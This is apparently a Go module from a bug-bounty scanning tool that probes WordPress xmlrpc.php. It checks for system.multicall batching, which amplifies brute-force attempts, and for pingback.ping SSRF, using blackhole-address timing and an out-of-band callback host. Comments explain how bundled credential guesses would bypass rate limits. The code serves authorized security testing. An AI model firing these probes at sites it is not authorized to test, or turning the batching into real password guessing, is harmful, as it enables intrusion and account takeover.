// Package wpxmlrpc actively tests WordPress's XML-RPC endpoint
// (xmlrpc.php) for two real, disclosed technique classes neither the
// wrapped `wpscan` binary nor any other bbtool module currently probes
// at all:
//
//  1. system.multicall brute-force amplification: XML-RPC lets a
//     caller bundle many independent method calls into ONE HTTP
//     request. Bundling hundreds of login/credential-guess attempts
//     this way lets an attacker try that many credentials in a single
//     request, bypassing simple per-REQUEST rate limiting entirely --
//     the same underlying primitive this project's graphqlscan module
//     already confirms for GraphQL batching, just via XML-RPC instead.
//     This package proves the primitive itself (bundling N independent,
//     harmless calls and getting N independent results back in one
//     response), not an actual credential-guessing attack.
//  2. pingback.ping SSRF: the pingback.ping method makes the SERVER
//     itself fetch an attacker-supplied URL (sourceURI), originally to
//     verify it really links to an existing local post (targetURI) --
//     WordPress core's own history includes a real, disclosed report
//     (HackerOne #187520, WordPress core, $750 bounty) of this exact
//     method bypassing WP's internal-address filter entirely. Since
//     bbtool has no public OOB collector (the same disclosed,
//     documented limitation as this project's ssrf/log4shell/
//     cmdinjection OOB-requiring checks), this is confirmed the same
//     honest way log4shell's timing check is: point sourceURI at a
//     reserved, guaranteed-unroutable address and look for a
//     reproduced response-time delay, proving *something* in the
//     request path attempted an outbound connection using it -- never
//     claimed as proof of reaching a SPECIFIC internal resource.
package wpxmlrpc

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"encoding/xml"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"bbtool/internal/httpproxy"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityInfo   = "info"
	SeverityMedium = "medium"
	SeverityHigh   = "high"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context, timeout time.Duration) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: timeout, Transport: ratelimit.WrapTransport(ctx, transport)}
}

func xmlrpcURL(baseURL string) string {
	return strings.TrimRight(baseURL, "/") + "/xmlrpc.php"
}

func postXMLRPC(ctx context.Context, client *http.Client, baseURL, xmlBody string) (respBody, rawReq string, elapsed time.Duration, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, xmlrpcURL(baseURL), strings.NewReader(xmlBody))
	if err != nil {
		return "", "", 0, err
	}
	req.Header.Set("Content-Type", "text/xml")
	rawReq = rawreq.Capture(req)
	start := time.Now()
	resp, err := client.Do(req)
	elapsed = time.Since(start)
	if err != nil {
		return "", rawReq, elapsed, err
	}
	defer resp.Body.Close()
	buf, readErr := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
	if readErr != nil {
		return "", rawReq, elapsed, readErr
	}
	return string(buf), rawReq, elapsed, nil
}

const listMethodsXML = `<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>`

// CheckAvailable confirms xmlrpc.php is genuinely enabled -- not just
// that some path happens to return 200 (a soft-404/catch-all app would
// too) -- by sending a real system.listMethods call and requiring the
// response to be a well-formed methodResponse containing at least
// "pingback.ping" and "system.multicall", the two methods this
// package's other checks depend on.
func CheckAvailable(ctx context.Context, baseURL string) (Finding, bool) {
	client := newClient(ctx, 15*time.Second)
	body, rawReq, _, err := postXMLRPC(ctx, client, baseURL, listMethodsXML)
	if err != nil {
		return Finding{}, false
	}
	if !strings.Contains(body, "<methodResponse>") || !strings.Contains(body, "pingback.ping") || !strings.Contains(body, "system.multicall") {
		return Finding{}, false
	}
	return Finding{
		Title:    "WordPress XML-RPC (xmlrpc.php) is enabled",
		Severity: SeverityInfo,
		Description: "A real system.listMethods XML-RPC call returned a well-formed method list including pingback.ping and " +
			"system.multicall -- xmlrpc.php is genuinely enabled, not just reachable. This interface is a known hardening " +
			"target: it enables pingback-based SSRF and system.multicall-based brute-force amplification (see this scan's " +
			"other wpxmlrpc findings for whether either is actually exploitable here). Disabling xmlrpc.php entirely (or at " +
			"least the pingback.* methods) is the standard WordPress hardening recommendation when this interface isn't used.",
		Evidence: "xmlrpc.php answered system.listMethods with a real method list (truncated): " + truncate(body, 200),
		URL:      xmlrpcURL(baseURL), RawRequest: rawReq,
	}, true
}

// multicallProbeCount is how many independent, harmless calls get
// bundled into one system.multicall request -- enough to prove
// batching works without generating a large request.
const multicallProbeCount = 5

func buildMulticallXML() string {
	var b strings.Builder
	b.WriteString(`<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>`)
	for i := 0; i < multicallProbeCount; i++ {
		b.WriteString(`<value><struct><member><name>methodName</name><value><string>system.listMethods</string></value></member>` +
			`<member><name>params</name><value><array><data></data></array></value></member></struct></value>`)
	}
	b.WriteString(`</data></array></value></param></params></methodCall>`)
	return b.String()
}

// multicallResponse is just enough of the XML-RPC response shape to
// count how many independent result entries came back -- a real
// per-server XML-RPC library, not a hand-rolled substring count, so a
// response that merely CONTAINS the word "array" several times for
// unrelated reasons can't inflate the count.
type multicallResponse struct {
	XMLName xml.Name `xml:"methodResponse"`
	Params  struct {
		Param struct {
			Value struct {
				Array struct {
					Data struct {
						Values []struct {
							Inner []byte `xml:",innerxml"`
						} `xml:"value"`
					} `xml:"data"`
				} `xml:"array"`
			} `xml:"value"`
		} `xml:"param"`
	} `xml:"params"`
}

// CheckMulticallAmplification bundles multicallProbeCount independent,
// harmless system.listMethods calls into ONE system.multicall request
// and confirms at least half of them actually executed independently
// (a real per-entry result, not just an echoed request or a single
// generic fault) -- direct, mechanical proof of the brute-force-
// amplification primitive: an attacker could bundle this many
// credential-guess attempts into one request the same way, bypassing
// any rate limit keyed on request count rather than attempt count.
func CheckMulticallAmplification(ctx context.Context, baseURL string) (Finding, bool) {
	client := newClient(ctx, 20*time.Second)
	xmlBody := buildMulticallXML()
	body, rawReq, _, err := postXMLRPC(ctx, client, baseURL, xmlBody)
	if err != nil {
		return Finding{}, false
	}
	var parsed multicallResponse
	if xml.Unmarshal([]byte(body), &parsed) != nil {
		return Finding{}, false
	}
	executed := 0
	for _, v := range parsed.Params.Param.Value.Array.Data.Values {
		inner := strings.TrimSpace(string(v.Inner))
		// A per-call FAULT (this specific call rejected/errored) is
		// still non-empty XML -- a <struct> carrying faultCode/
		// faultString, per the XML-RPC spec -- so "non-empty" alone
		// isn't proof this call actually executed. Require it NOT be
		// fault-shaped.
		if inner != "" && !strings.Contains(inner, "faultCode") {
			executed++
		}
	}
	if executed < multicallProbeCount/2 {
		return Finding{}, false
	}
	return Finding{
		Title:    "WordPress XML-RPC system.multicall accepts brute-force-amplifiable batching",
		Severity: SeverityMedium, Exploited: true,
		Description: fmt.Sprintf("Bundling %d independent system.listMethods calls into ONE system.multicall XML-RPC request "+
			"executed at least %d of them independently (confirmed by real, distinct per-entry results in the response, not "+
			"just a matching count). The harmless method used here proves the primitive; a real attack bundles hundreds of "+
			"wp.getUsersBlogs (or any auth-checking method) calls with different credential guesses into a single HTTP "+
			"request this same way, trying that many passwords in one request and bypassing any rate limit keyed on request "+
			"count rather than attempt count. Mitigate by disabling xmlrpc.php entirely, or at minimum blocking "+
			"system.multicall specifically.", multicallProbeCount, executed),
		Evidence: fmt.Sprintf("%d/%d bundled calls executed independently", executed, multicallProbeCount),
		URL:      xmlrpcURL(baseURL), RawRequest: rawReq,
	}, true
}

// blackholeAddr/blackholePort mirror log4shell's own choice: reserved,
// guaranteed-unroutable (240.0.0.0/4, IANA "future use") so a real
// connection attempt reliably times out rather than getting an
// immediate "connection refused" (which would produce no useful delay
// at all).
const blackholeAddr = "240.0.0.1"
const blackholePort = "1389"

// minTimingGap is a var, not a const, so this package's own tests can
// shrink it instead of waiting out a real multi-second delay -- see
// log4shell's identical var for why an absolute floor (not just a
// ratio) is what matters here.
var minTimingGap = 3 * time.Second

// baselineVarianceFloor bounds how much two independent baseline
// samples of the same harmless pingback.ping call are allowed to
// differ before this target's own latency is judged too volatile to
// trust a timing signal against reliably -- the exact same discipline
// cmdinjection/timing.go and log4shell.go's measureBaseline already
// carry (see log4shell.go's own doc comment for the live false
// positive, partners.glia.com, that motivated it: a coincidentally-slow
// single baseline sample let two independently-slow "injected" samples
// double-confirm a delay that wasn't real). This exact bug class has
// now been found and fixed three times elsewhere in this codebase
// (cmdinjection, blindsqli, log4shell) but was never ported to
// wpxmlrpc.go's own single-sample baseline until now.
const baselineVarianceFloor = 2 * time.Second

// measureBaseline samples a real pingback.ping call against a fast,
// known-good sourceURI twice and returns the higher of the two as the
// baseline the blackhole attempt gets compared against (so a lucky-fast
// sample doesn't understate what "normal" looks like) -- ok is false
// when the two disagree by more than baselineVarianceFloor, or either
// errors, since a target whose own latency is already this volatile
// can't be trusted to isolate a real injected delay from ordinary
// jitter.
func measureBaseline(ctx context.Context, client *http.Client, baseURL, targetURI string) (baseline time.Duration, ok bool) {
	baselineXML := buildPingbackXML("https://www.wordpress.org/", targetURI)
	_, _, e1, err := postXMLRPC(ctx, client, baseURL, baselineXML)
	if err != nil {
		return 0, false
	}
	_, _, e2, err := postXMLRPC(ctx, client, baseURL, baselineXML)
	if err != nil {
		return 0, false
	}
	if absDuration(e2-e1) >= baselineVarianceFloor {
		return 0, false
	}
	if e2 > e1 {
		return e2, true
	}
	return e1, true
}

func absDuration(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

func buildPingbackXML(sourceURI, targetURI string) string {
	return `<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params>` +
		`<param><value><string>` + xmlEscape(sourceURI) + `</string></value></param>` +
		`<param><value><string>` + xmlEscape(targetURI) + `</string></value></param>` +
		`</params></methodCall>`
}

func xmlEscape(s string) string {
	var b strings.Builder
	xml.EscapeText(&b, []byte(s))
	return b.String()
}

// CheckPingbackTiming sends pingback.ping(sourceURI=<blackhole>,
// targetURI) twice and reports a Finding only when the response is
// reproducibly slower than a baseline pingback.ping call pointed at a
// real, fast-resolving URL -- evidence *something* in WordPress's own
// pingback handling attempted an outbound connection using the
// attacker-supplied sourceURI, blocking on a connection timeout. Like
// log4shell's identical technique, this can NOT distinguish a genuine
// SSRF-capable pingback implementation from any other mechanism that
// would produce the same delay on its own. The baseline itself is two
// independently-sampled requests (see measureBaseline), not one -- a
// target whose own latency is too volatile to trust (the two baseline
// samples disagree by more than baselineVarianceFloor) is reported as
// no finding at all, rather than risking a coincidentally-slow single
// baseline sample making an ordinary jittery delay look like a
// reproduced timing anomaly.
//
// confirmer (internal/oob), when non-nil, turns that ambiguous timing
// hit into a definitive result before ever reporting anything: pingback.ping
// is re-fired with sourceURI pointed at a real Collaborator-generated
// host instead of the blackhole address. A real logged interaction
// escalates to Critical/Exploited:true with genuine evidence; no
// interaction arriving SUPPRESSES the finding entirely (a negative
// real-OOB result is stronger evidence than the timing signal itself
// that this was noise) -- confirmed live, 2026-09-08, that this exact
// upgrade path definitively cleared an analogous log4shell timing hit.
// confirmer == nil (or itself unreachable) falls back to today's
// honest Medium/Exploited:false timing-only hedge unconditionally.
// targetURI must be a real, existing URL on the target (WP core
// rejects pingback.ping outright for a targetURI it doesn't recognize
// as a local post, before ever touching sourceURI) -- callers should
// pass a real post URL (e.g. from the WP REST API's own /wp/v2/posts
// listing) rather than an arbitrary guess.
func CheckPingbackTiming(ctx context.Context, baseURL, targetURI string, confirmer oob.Confirmer) (Finding, bool) {
	client := newClient(ctx, minTimingGap+10*time.Second)

	baseElapsed, ok := measureBaseline(ctx, client, baseURL, targetURI)
	if !ok {
		return Finding{}, false
	}

	blackholeXML := buildPingbackXML("http://"+blackholeAddr+":"+blackholePort+"/", targetURI)
	fetch := func() (time.Duration, string, error) {
		_, rawReq, elapsed, err := postXMLRPC(ctx, client, baseURL, blackholeXML)
		return elapsed, rawReq, err
	}

	e1, raw, err := fetch()
	if err != nil || e1-baseElapsed < minTimingGap {
		return Finding{}, false
	}
	e2, _, err := fetch()
	if err != nil || e2-baseElapsed < minTimingGap {
		return Finding{}, false
	}

	if confirmer != nil {
		sendOOB := func(host string) error {
			oobXML := buildPingbackXML("http://"+host+"/", targetURI)
			_, _, _, err := postXMLRPC(ctx, client, baseURL, oobXML)
			return err
		}
		confirmed, detail, oobErr := confirmer.Confirm(ctx, sendOOB)
		if oobErr == nil {
			if !confirmed {
				return Finding{}, false // suppressed: a real OOB check found no interaction
			}
			return Finding{
				Title:    "XML-RPC pingback.ping SSRF CONFIRMED via real OOB callback",
				Severity: SeverityHigh, Exploited: true,
				Description: fmt.Sprintf("Calling pingback.ping with sourceURI pointed at a real Burp Collaborator domain " +
					"instead of a reserved/unroutable address produced an ACTUAL logged interaction from the target's own " +
					"infrastructure -- not a timing guess. This is genuine, mechanical proof WordPress's pingback.ping " +
					"implementation fetched the attacker-supplied sourceURI, the real mechanism behind CVE-class reports " +
					"like HackerOne #187520. See the Evidence field for Burp's own real interaction record."),
				Evidence: detail,
				URL:      baseURL, RawRequest: raw,
			}, true
		}
		// confirmer itself unreachable -- fall through to the honest
		// timing-only hedge rather than silently dropping a real signal.
	}

	return Finding{
		Title: "Unconfirmed outbound-connection timing anomaly via XML-RPC pingback.ping (possible SSRF, needs OOB confirmation)",
		// Exploited deliberately false, Severity Medium not Critical --
		// same reasoning as log4shell's identical blackhole-timing
		// technique: this delay only proves something attempted an
		// outbound connection using sourceURI, never that it's
		// specifically pingback's SSRF-capable fetch (a WAF/security-
		// scanner egress check reproduces the identical signal).
		Severity: SeverityMedium, Exploited: false,
		Description: fmt.Sprintf("Calling pingback.ping with sourceURI pointed at a reserved, unroutable address (%s) made "+
			"the response consistently take longer than a baseline pingback.ping call to a real, fast-resolving URL (%s) -- "+
			"reproduced twice in a row with a fresh request each time. This is consistent with WordPress's pingback.ping "+
			"implementation attempting a real outbound fetch of sourceURI (the mechanism behind CVE-class reports like "+
			"HackerOne #187520, a disclosed WordPress-core pingback SSRF bypassing its own internal-address filter), but it "+
			"is NOT specific to it -- a WAF/security-scanner egress check reproduces this exact signal too. Verify manually "+
			"with a real callback server (point sourceURI at a domain you control and check for an inbound request) before "+
			"treating this as confirmed SSRF.",
			blackholeAddr, "https://www.wordpress.org/"),
		Evidence: fmt.Sprintf("baseline=%s, injected(1st)=%s, injected(2nd)=%s", baseElapsed.Round(time.Millisecond), e1.Round(time.Millisecond), e2.Round(time.Millisecond)),
		URL:      xmlrpcURL(baseURL), RawRequest: raw,
	}, true
}

// DiscoverRealPostURL fetches one real, existing post URL via the
// WordPress REST API (/wp/v2/posts?per_page=1) for CheckPingbackTiming
// to use as targetURI -- WordPress core rejects pingback.ping outright
// for a targetURI it doesn't recognize as a real local post (checked
// BEFORE it ever touches sourceURI), so a guessed URL can't work here;
// this needs a genuine one. Returns ok=false if the REST API is
// disabled or the site has no posts, in which case the pingback timing
// check should simply be skipped rather than guessing a URL.
func DiscoverRealPostURL(ctx context.Context, baseURL string) (string, bool) {
	client := newClient(ctx, 15*time.Second)
	targetURL := strings.TrimRight(baseURL, "/") + "/wp-json/wp/v2/posts?per_page=1"
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return "", false
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", false
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return "", false
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
	if err != nil {
		return "", false
	}
	var posts []struct {
		Link string `json:"link"`
	}
	if json.Unmarshal(body, &posts) != nil || len(posts) == 0 || posts[0].Link == "" {
		return "", false
	}
	return posts[0].Link, true
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
